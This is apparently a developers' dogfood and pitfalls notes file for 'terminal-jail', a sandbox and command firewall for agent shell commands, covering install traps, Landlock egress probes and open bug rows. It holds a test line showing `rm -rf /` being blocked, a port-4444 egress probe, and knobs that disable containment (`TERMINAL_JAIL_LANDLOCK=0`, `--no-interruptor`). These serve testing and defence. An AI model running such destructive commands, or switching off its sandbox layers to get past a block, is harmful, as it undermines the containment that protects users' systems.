`./install.sh --rule-pack-file <file>` (base install completes even if the
pack is refused: loud skip + exit 2; check the exit code). Iterate with
`./install.sh --unrule-pack <name> && ./install.sh --rule-pack-file …` —
a changed external file NEVER replaces an installed pack silently (TJ-DF-041
asks for a --replace flag / printed destination). THE FRESH-HOST TRAP
(TJ-DF-040, P1): on a host without PyYAML the engine prints
"UNPARSEABLE rule file … NOT loaded" per verdict and ALLOWS EVERYTHING
(fail-open) while the sandbox still runs — install python3-yaml (distro
package; pip needs --break-system-packages on Debian 13) and re-verify with
a bridge verdict (`action=block layer=pack`, not `layer=engine`) before
trusting pack rules. `metrics-export.py` (T7.5) currently exports
structurally-zero counters (TJ-DF-033) — do not chart it as telemetry.

## Board & history

- Board: `.coding-hermes/board/tasks.jsonl` (JSONL v2.1 — append rows in
  that schema; there is no tasks.md anymore).
- Dogfood runs: 2026-08-10 (TJ-DF-001..010 — all complete, verified),
  2026-08-19 (TJ-DF-011..014 — 011/012 security, 013 docs, 014 hygiene;
  all complete). Refreshed 2026-08-22 (TJ-GAP-040) — pitfalls reflect
  fixed reality; verify against the board before trusting lists.
  2026-09-15/16/17 runs: DF-TERMINAL-JAIL-1..14 — 1..6 + 8 complete and
  re-verified live at HEAD; 7/9/10 + 11/12/13 open; 14 = SKIPPED-install-bunker
  (bunker spawn broken on las-bunker-03, infra owner).
  E2E-001 is the recurring full-battery tick; NEVER-DONE the audit tick.
- Commits must carry `Co-authored-by: Alexis Okuwa <wojonstech@gmail.com>`
  and pass `gitreins guard` (see AGENTS.md).

## Fresh-time additions (run 17, verified live 2026-10-17 at 34b2bf0)

**Install PATH-skip ladder (REVIEW-TJ-014 / INT-CI-007).** `install.sh`
skips the rc-file PATH block when the first hit of: `--no-path` flag >
`SUDO_USER` set > `CI` truthy (0/false/no/off do NOT count) > `TERMINAL_JAIL_INSTALL_DIR`
under `/tmp` (suppressed by `TERMINAL_JAIL_TEST=1`). The skip notice prints
to the INSTALL LOG, never writes the rc file; `--no-path` is a bare flag
(`--no-path=1` exits 2 with nothing written). Tests that must prove
PATH-append behavior build their own env with `CI="" SUDO_USER="" TERMINAL_JAIL_TEST=1`
— never inherit from the calling shell (that CI-env leak was INT-CI-007).

**Egress tier (TERMINAL_JAIL_LANDLOCK_NET=1) current reality (RE-VERIFIED
2026-10-19 at 29ae69f, run 20 — TJ-DF-046 fixed).** The kernel/loader
contract is real AND the tier now attaches on the plain-allow path: with the
knob on, a `rule_id=null` / `action=allow` command (`python3 -c
socket.connect` — the README's own flagship shape) to a non-allowlisted port
is denied EPERM at the kernel by `landlock-net-loader.py`, printed with the
`kernel egress tier APPLIED — TCP connect() restricted to ports [...]`
banner, and `TERMINAL_JAIL_LANDLOCK_NET_ALLOW=9999` lets the same command
through. Non-attach outcomes on that path name their cause loudly
(unreadable loader, missing loader, unreachable parents, invalid allowlist).
TWO caveats remain: (a) the AUTO-SANDBOX/modify path splices the loader
without a readability preflight, so an unreadable loader kills the command
(raw `python3: can't open file …: [Errno 13]`, rc=2, no named cause) —
TJ-DF-050; (b) a 0750/0700 `$HOME` makes the loaders unreachable for the
payload uid, so on that class of box the tiers degrade loudly on EVERY launch
even though the installer's ceiling line says the kernel "CAN engage" (that
line states the kernel ceiling, not the install layout). Verify egress
behaviour through the CLI at a fresh install; the loader seam stays the
fallback oracle.

**Perf anchor (TJ-DF-048).** With load recorded in the run (1-min loadavg
29–42, fleet-cron saturated), interleaved ON/OFF medians gave ~+120ms per
wrapped invocation from the fs tier (≈+80ms of it inside
landlock-loader.py itself). Never sequential-A/B this repo on a shared
host: interleaved pairs + the loadavg line in the row are the standard.

## Run 20 additions (2026-10-19, verified live at 29ae69f)

**The install now self-reports its containment ceiling — and one arm lies.**
Every install prints one `containment ceiling (Landlock)` line before `done.`
(README §Install): `fs tier CAN engage and net (egress) tier CAN engage (…ABI N >= 4…)`,
`fs … net CANNOT (ABI N < 4 …)`, `NEITHER … can engage`, or `unknown`. Verified
correct for a real host (ABI 8 here) and for stubbed ABI-3/DEGRADED arms, and
the line matched the run-time behaviour in the same session. But when
`scripts/landlock-capability-probe.py` is ABSENT from the install source the
line prints a fabricated `net (egress) tier CANNOT (Landlock ABI 0 < 4)` —
a leftover `FULL` from the pidns probe — instead of the documented `unknown`
(TJ-DF-049). Do not read the ABI in that line as measured until that row is
fixed; run `python3 scripts/landlock-capability-probe.py` yourself.

**Launching on the fleet's own base image: expect a refusal, use `--user`.**
A stock Ubuntu-kernel bunker agent (6.8.0-142) denies bare unprivileged PID
namespaces: `./standalone/terminal-jail sh -c …` exits 2 with
`namespace creation failed (unshare exit 1)` plus the AppArmor
`unprivileged_userns` cause and the `--user`/composed remediation. That is
documented behaviour, not a bug, but it IS the quickstart's first command —
plan a `--user` (mapping-less: PID ns + firewall, no fs isolation) or
composed launch on that class of host. The launch shares the HOST network
namespace (`ip -o addr` inside shows the host's `eth0`), as README's
"SANDBOXED — not network-contained" states.

**Reading a fresh-box egress probe.** Drive the tier with a payload that
prints a verdict from `socket.connect(...)` alone. If your listener is a bare
`python3 -m http.server`, a successful TCP connect still shows up as a
`TimeoutError` on `recv` (the server never writes first) — a post-connect
recv timeout is evidence the connect SUCCEEDED; only an
`EPERM`/`PermissionError` at connect is the kernel deny.

**Fresh-machine install leg in one sitting (the fleet battery may be down).**
`bunker-qa.sh launch` currently renders an EMPTY battery (unescaped
`$UI_PORTS` in the generated heredoc under `set -u`) and aborts after spawning
(INT-CI-009) — when that happens, run the leg by hand: spawn
(`bunker spawn --server bunker-mvp --ttl 2h`), clone the documented https
origin inside, run `./install.sh` verbatim (measured 1.09 s on a fresh agent,
clone 2.08 s), smoke `--version` + the bridge block + the landlock probe, then
`bunker destroy <id> --server <server>` and re-read the list after ~90 s.
Stage scripts with `bunker cp <local> <agent>:<rel-path>` and run them with
`bunker exec <id> --server <server> -- bash -c 'bash $HOME/script.sh'`;
harvest with `bash -c 'cat $HOME/leg.log'` (a bare `bunker exec … cat 'path'`
passes the quotes literally).

## Run 21 additions (2026-10-20, verified live at 2177a3c/319e02b)

**The payload's shape selects the path you are testing — pick deliberately.**
`python3 -c '<code>'` matches no interruptor rule and runs the **plain-allow**
path (`{"action":"allow","rule_id":null}`); `python3 /path/to/script.py` matches
`auto-script` and runs the **modify** (engine-rewrite) path. A "plain-allow"
ladder that passes a script file is measuring the modify path instead.

**Composed mode (`TERMINAL_JAIL_COMPOSED=on`) can print the egress tier BOTH
ways in one launch.** On a box whose home is mode 750 (a stock bunker agent), one
composed launch emits `WARNING: Landlock network (egress) tier not applied (…
not reachable by the launch's payload uid (a parent … lacks o+x …))` **and**,
seconds later, `composed layers — egress: enforced by terminal-jail` plus
`kernel egress tier APPLIED`. The APPLIED half is the truth there (a
non-allowlisted port returns `errno=13`), so **never judge the tier from the
warning line alone** — judge it from `connect()`'s errno. Tracked as TJ-DF-051;
the same double reporting duplicates the refusal line for an invalid
`TERMINAL_JAIL_LANDLOCK_NET_ALLOW` token.

**A 750 home or a 750 directory is not by itself the trigger.** On a
mapping-capable host the plain bwrap launch applies the tier through a 750 parent
with no degrade line (A/B: parent 750 vs 755, both `APPLIED`). What turns it into
a false degrade line is the composed/userns-less shape, where the engine's
`_world_traversable` gate (which assumes the payload runs as `nobody`) is
consulted alongside the composed attach.

**Drive the tier with errno, not with a listener.** `connect()` to an
allowlisted port with nothing listening gives `ECONNREFUSED (111)`; a
kernel-denied port gives `EACCES (13)`. That difference is enough to build a
whole ladder without binding anything — useful where the agent's loopback is
shared with the host.

**Knob spellings.** `TERMINAL_JAIL_LANDLOCK_NET=true|TRUE|Yes|ON|1|yes|on`
attach; `0|false|no|off|2|garbage|" 1"` stay off **with no notice at all**
(README:450 documents the fallback). A silent transcript is not evidence the tier
ran — check the port's errno.

**The installed layout, exactly.** `install.sh` writes the wrapper to
`$TERMINAL_JAIL_INSTALL_DIR/terminal-jail` and the loader/plugin tree to
`$TERMINAL_JAIL_INSTALL_DIR/../lib/terminal-jail/`. A scratch copy of
`standalone/` alone refuses with `COMMAND BLOCKED — interruptor-bridge-unavailable`
unless you pass `TERMINAL_JAIL_BRIDGE`; drive loader-reachability arms with
`TERMINAL_JAIL_LANDLOCK_NET_LOADER` instead of copying trees.

**Degrade arms, verbatim causes (both CLIs, 2026-10-20).** missing loader →
`… not found (searched <script-dir> and <lib-dir>)`; unreadable loader →
`the payload cannot read <path> in the launch that would run it`; composed/0750
home → `… not reachable by the launch's payload uid (a parent … lacks o+x — e.g.
a 0700/0750 home)`. Each is followed by `commands run with network egress
unchanged` — the payload still runs, so a degraded leg is not a failed command.


## Dogfood 2026-10-29 — external pack and bunker boundary

The shortest schema path is not a substitute for a real pack smoke. Author a pack, run `python3 scripts/rule-pack-tool.py validate`, then install it with `./install.sh --no-path --rule-pack-file`. Use an engine-dispatchable matcher (`pattern`, not guessed names such as `command_prefix`); the validator will refuse unsupported types with rc=2. Treat that refusal as authoring friction and verify that the installer still leaves the base install in the documented state.

A fresh-machine install is unverified when `bunker-qa.sh` cannot sync the spawned agent. On 2026-10-29 the helper spawned `dbccd074` on bunker-las-03 but its SSH port 2223 refused; the agent was explicitly destroyed and the server list confirmed no residue. Report `SKIPPED-install-bunker`, never PASS, until a clone/install/smoke sequence runs on the agent.


## 2026-10-29 resident bridge and install notes

Use a short explicit `TERMINAL_JAIL_BRIDGE_SOCK` path when starting the resident bridge. The daemon creates a 0600 AF_UNIX socket, serves the same six-field verdict contract as the one-shot bridge, serializes concurrent clients, and removes the socket on SIGTERM to the Python daemon. A deeply nested HOME/XDG runtime path can fail the default socket with `[resident-bridge] bind failed: AF_UNIX path too long`; this is a runtime path limitation, not a policy verdict.

The resident path measured 34.32ms warm median for `echo hello` over ten samples, compared with 88.34ms for the one-shot bridge. Neither is user-noticeable at low documented cadence.


## Dogfood 2026-11-08 — using the published v1.3.1 artifacts

Install the wheel into a venv as a stranger would (`pip install terminal_jail-1.3.1-py3-none-any.whl`,
then `terminal-jail --version` → 1.3.1) and know what breaks before you trust it:

- **Put the venv on PATH.** The bundled bash CLI runs the interruptor bridge as `python3 "$bridge"`
  (`standalone/terminal-jail:321`), so with a python3 that cannot import `terminal_jail` first on PATH
  (absolute-path invocation, a shim, a cron or agent command) the wrapper fail-closes and blocks EVERY
  command with `[bridge-error] interruptor engine not importable` (rc=126). `PATH=<venv>/bin:$PATH
  <venv>/bin/terminal-jail <cmd>` is the working shape; `--no-interruptor` bypasses the firewall but also
  drops it.
- **The Landlock tiers are inert in wheel installs.** Both bundled loaders warn
  `… tier module not found next to the loader` because the loader's upward search never visits
  `site-packages/terminal_jail/interruptor/`, where `landlock.py` / `landlock_net.py` live. Treat
  “wheel provides the loaders” as “the loaders exist”, not “the tier applies”. The seccomp tier does work
  from the wheel (`Seccomp: 2`, one filter).
- **Release mode (`TERMINAL_JAIL_USE_RELEASE=1`) cannot install from this project's own releases.**
  `install.sh` fetches `<base>/terminal-jail` and `<base>/terminal-jail.sha256`; the published assets are
  `terminal_jail-<ver>-py3-none-any.whl`, `.tar.gz` and `SHA256SUMS`. Default version is 1.2.0, whose
  release carries no assets at all. Use the source path (`git clone` + `./install.sh`) unless those rows
  are fixed.
- For a fresh-machine battery, pull the failing cell's own log off the agent
  (`bunker exec --server <s> <agent> --raw -- tail <home>/qa-logs-*/tests.log`); the evidence JSONL
  truncates pytest output to progress dots.
## Run 24 additions (2026-11-14 fire 5, verified live at 8aad6df)

### When `terminal-jail make` returns 126 and the error mentions python3

Symptom — build command, empty stdout, `rc=126`, and one line of stderr ending:

```
bash: line 1: /home/<you>/.hermes/.../venv/bin/python3: Permission denied
```

This is **not** your Makefile and not a missing interpreter. The `auto-make` rewrite runs the command through
`unshare ... bash -c "python3 <landlock-loader.py> -- <cmd>"`, and the filesystem tier denies the interpreter path when
`python3` resolves inside a directory the payload uid cannot traverse (`0700` home subdirectories are the usual case —
`~/.hermes`, `~/.local/state/...`, any venv under a private dir).

Diagnose in one command each:

```bash
command -v python3                      # which interpreter the rewrite will splice
namei -l "$(command -v python3)"        # walk the modes; a 0700 ancestor is the smoking gun
TERMINAL_JAIL_LANDLOCK=0 terminal-jail make   # works  -> the tier is the cause, not the build
```

Workaround that works today: run the build with `TERMINAL_JAIL_LANDLOCK=0` (you lose filesystem containment for that
command). `TERMINAL_JAIL_PYTHON=/usr/bin/python3 terminal-jail make` does **not** work yet — the pin is ignored on the
modify rewrite (pending `RELEASE-TJ-021`); tracked as `TJ-REVIEW-074-R2`.

Read the verdict event with care: `{"event":"verdict","action":"modify",...,"reason":"Command modified by
auto-sandbox"}` means *the rewrite was applied*, not *the command ran*. There is no outcome event for the modify path,
so `rc` plus the presence of your own output is the only honest success signal. Assert on output, never on `rc=0`
alone, and never on the verdict event.

## Run 25 additions (2026-11-17, verified live at 9aff5bd on the installed 1.3.4)

### What v1.3.4 actually fixed (and how to prove it yourself)

1. **A dead rule is now loud.** A user rule whose `match.type` is outside the dispatch table
   (`pattern|command|pipeline|subcommand|path|composite|syscall|network|heredoc` — `regex` is NOT one,
   even though `regex` is a legal *field*) prints a load-time `WARNING` naming the rule id, the bad
   type, the accepted types and the file, AND writes that reason into the `verdict` event:
   `"reason":"User rule '<id>' has Unknown match type '<t>'; accepted types: …"`. The command still
   runs (fail-safe). Reproduce in one command:

   ```bash
   printf 'rules:\n  - {id: user-x, priority: 900, action: block,\n     match: {type: regex, pattern: "^whoami$"}}\n' \
     > ~/.config/terminal-jail/rules.d/zz-probe.yaml
   terminal-jail whoami 2>&1 | head -3     # WARNING + verdict reason, rc=0
   ```

2. **Unknown `action`** behaves the same way (`has unknown action 'quaranteen' — allowing (fail-safe)`),
   and an unknown type/action inside a **pack** is refused at install time by
   `scripts/rule-pack-tool.py validate` (exit 2, named valid list) — packs cannot ship the dead-rule class.
3. **The bundled CLI is byte-identical to the standalone CLI** (md5 `5ff90915…`, 91,493 B, same for
   `seccomp-loader.py`), so a wheel/bundled install runs the same wrapper.

### The egress tier: how to prove it is the KERNEL denying

Never test the egress tier with a blocked-by-policy command (you cannot tell a rule verdict from a
kernel denial). Use a script that reports `errno`, and run the arms back-to-back:

```bash
# probe: two connects, one outside the default allowlist, one inside
python3 - <<'PY'   # in practice: keep it in a file, /tmp, world-readable
import socket
for port in (4444, 443):
    s = socket.socket(); s.settimeout(6)
    try: s.connect(("1.1.1.1" if port == 4444 else "example.com", port)); print(port, "CONNECTED")
    except OSError as e: print(port, "errno", e.errno, e.strerror)
PY
```

| arm | invocation | expected |
|---|---|---|
| off (default) | `terminal-jail python3 probe.py` | 4444 upstream-timeout/refused, 443 CONNECTED |
| on | `TERMINAL_JAIL_LANDLOCK_NET=1 terminal-jail python3 probe.py` | 4444 **errno=13**, 443 CONNECTED, plus `kernel egress tier APPLIED — ports [22, 53, 80, 443]` |
| deny-all | `…_NET=1 …_NET_ALLOW= terminal-jail …` | both **errno=13** |

`errno=13` (EACCES) with the `APPLIED` notice on the same run = kernel denial. If you see the notice
`not applied` instead, the tier is not protecting that launch — read its named cause (loader
unreachable / 0700 parent / ABI < 4) before drawing any conclusion.

### Two conditions that make the payload, not the tier, fail

- **`python3` inside a `0700` parent** (`~/.hermes/.../venv/bin/python3`, ssh-key dirs, scratch HOMEs
  under a private cache dir): the modify wrap REFUSES before launching since the
  TJ-REVIEW-074-R2 fix (verified live 2026-11-20, run 26): rc=2, stdout empty, one line
  `auto-sandbox modify unavailable (the rewrite's payload starts with the interpreter 'python3'
  (<resolved path>), which the filesystem tier's Landlock domain cannot execute … command not
  run …)`. Remedies, both verified: `TERMINAL_JAIL_PYTHON=/usr/bin/python3` or
  `TERMINAL_JAIL_LANDLOCK=0`. The interpreter must be a REAL FILE — a symlink is evaluated at
  its final inode, so one pointing into `/usr` runs. And the hostile tree must NOT live under
  `/tmp`: the tier grants the kernel tmpdirs as write roots, so a /tmp-based rig can never
  reproduce the refusal (diagnostics 26.2).
- **HOME under a 0700 parent** also makes the *loaders* unreachable, which prints the v1.3.4
  `landlock-net-loader.py is not reachable … lacks o+x` warning instead of applying either tier.

### Block-rule control arms: pick an unlisted command

`echo`, `ls`, `cat`, `date` and friends carry builtin **allow** rules at priority 500, and builtin
layers run before user rules, so a new-id user `block` on `^echo …$` will NOT fire — the verdict says
`"rule_id":"allow-echo","layer":"yaml"`. Use a command with no builtin allow (`hostname`, `uptime`,
`whoami` in the shipped set) when proving a block rule, and read `layer`/`rule_id` in the verdict to
know which layer decided. A same-ID user file does override a builtin.

### Fresh-machine (bunker) notes for this project

- `fresh-install` cell installs `terminal-jail-1.3.4` cleanly; that is the installability proof.
- `tests` cell can be red for a HOST reason: `plugin/test_install.py::test_release_wheel_install_without_unzip_uses_python_zipfile`
  unlinks a `testbin/unzip` shim that `_link_tools` only creates when the host HAS `unzip`. On a clean
  image: `FileNotFoundError` at `plugin/test_install.py:295` (was `:271` at `9aff5bd`), and `pytest -x`
  stops the suite at 3 % (`TJ-DF-071`). Measured across the whole CI matrix (3.11 / 3.12 / 3.13, the
  workflow's own command): with `unzip` hidden on PATH the suite fails **exactly this one test** and
  nothing else moves; a real clone with `unzip` present is `0 failed / 2081 passed`. So a red matrix
  `Run tests` job on a lean container is usually this one premise — check `unzip` before chasing it.
  Read `qa-logs-*/tests.log` on the agent **before** destroy; the ledger's `detail` is truncated.
- `bunker collect` can answer `COLLECT-ADOPT reason=recent tick-death-orphan` while the battery is
  alive and well — that is adoption of your own launch, not a lost agent.

## Run 26 additions (2026-11-20, verified live at e67e07e on the installed 1.3.4)

- **Broken `TERMINAL_JAIL_PYTHON` pin, firewall on** → rc=126, payload NOT run, cause
  named — but the BOX says `interruptor-bridge-unavailable` and its Fix text
  (`run ./install.sh / set TERMINAL_JAIL_BRIDGE`) is the wrong remedy. Read the LAST
  stderr line instead: `TERMINAL_JAIL_PYTHON=<pin> (<cause>) — … no silent fallback to
  python3`. TJ-DF-073 owns the box.
- **A tiered auto-sandbox launch prints a FALSE `Landlock filesystem tier not applied
  … commands run unchanged` warning on this host class** — the tier IS enforced (the
  un-namespaced trampoline applies it; Landlock inherits across the namespace) and the
  payload's fs behavior DID change. Prove containment with a canary: a Makefile target
  that cats a mode-600 file at `/run/user/1000/tj-canary` — denied under the tier,
  readable with `TERMINAL_JAIL_LANDLOCK=0`. TJ-DF-072 owns the warning.
- **The modify-path tier refusal (TJ-REVIEW-074-R2, now FIXED and verified)** fires
  only when the head interpreter is a real file under a carved surface AND the rig
  keeps that surface outside the tmp grants — see "Two conditions" above and
  diagnostics 26.1/26.2.
- **Kernel drift**: 7.0.0-43 denies setgroups in unprivileged userns → install summary
  prints fs-isolation `DEGRADED` with the sysctl remedy; the auto-sandbox uses the
  mapping-less prefix. Honest classification, not a regression (diagnostics 26.5).
- **A set TERMINAL_JAIL_PYTHON pin does NOT cover the payload's own interpreter on the
  modify path (TJ-DF-077, FIXED 3278b392 — the shape below is historical)**: the
  preflight validated the pin only, but the payload's
  argv[0] still resolved via PATH inside the sandbox. If that interpreter was outside
  the fs tier's grant set (harness/uv venv python3 under a 0700 tree), the payload
  starts and dies with a raw `Fatal Python error: Failed to import encodings module`,
  rc=1, NO named verdict — and the TJ-REVIEW-077 remedy text is what leads you there.
  Workaround that WORKS today: run the payload under a clean PATH whose python3 is
  coverable (`env PATH=/usr/bin:/bin terminal-jail python3 payload.py`), or drop the
  tier (`TERMINAL_JAIL_LANDLOCK=0`). Diagnose by printing `sys.executable` from the
  payload (evidence: .coding-hermes/evidence/2026-11-23-pin-preflight/ARMS.md).

### Run 28 — 2026-11-29 (HEAD d1f02867; PERF-006/007 landed the same day)

Verified live from a fresh scratch-HOME install (1.3.4): install rc=0 + ceiling line; jail PID inode
differs from host with `proc_view=private`; `rm -rf /` → 126 with boxed provenance; `--user` scrubs
identity; bridge allow/block transcripts exact; `scripts/rules-drift-probe.py` → `drift=0`.

- **The fs-tier disable knob is `TERMINAL_JAIL_LANDLOCK`, not `LANDLOCK`.** `LANDLOCK=0` is silently
  ignored — a "tier-off" control arm then still runs tiered and reads as "denied both ways". One
  probe error produced exactly that false alarm this run.
- **Running from `cwd == $HOME` declines the workdir grant and prints the TRUE warning** `Landlock
  filesystem tier not applied (working directory or HOME unavailable)` — rc stays 0. Not the
  TJ-DF-072 false-warning shape; run from a workdir for tiered launches.
- **TJ-DF-080 (OPEN, new): after the refusal's own remedy #1** (`TERMINAL_JAIL_PYTHON=/usr/bin/python3`)
  the auto-sandbox tail can die RAW: `/usr/bin/python3: can't open file
  '<install>/landlock-loader.py': [Errno 13] Permission denied`, rc=2, NO named verdict — when the
  install root sits outside the fs-tier grant set (e.g. a scratch HOME under `~/.hermes`, which the
  tier deliberately does not grant; `/tmp` installs work because temp dirs are granted).
  `TERMINAL_JAIL_LANDLOCK=0` runs rc=0. Workaround until fixed: install under `/tmp` (or any granted
  root) when you intend to use the modify path tiered.
- **TJ-DF-079 (OPEN, harness): the fresh-machine install leg cannot run.** `bunker-qa.sh launch` dies
  at repo sync with `line 979: /usr/bin/timeout: Argument list too long` (twice: 2026-11-26 and
  2026-11-29) because the tracked-but-ignored re-add list is base64'd TWICE into one ssh argv word
  (>131,072 chars). Hosts are healthy; do not re-launch expecting a different result until it lands.
  The list is 1,050-of-1,056 `.gitreins/history` paths and grows with every judge run — trimming the
  tracked set (`git rm -r --cached .gitreins/history` + gitignore) also unblocks it.
- **Timing reference (loadavg ~15/16c):** warm one-shot CLI verdict 243-319 ms (tier on, workdir cwd),
  cold 0.32-0.40 s, `--version` floor 0.03 s, resident bridge p50 4.3-5.9 ms. Numbers live in
  `docs/dogfood/2026-11-29-quickstart-and-install-transport.md`; nothing user-noticeable.
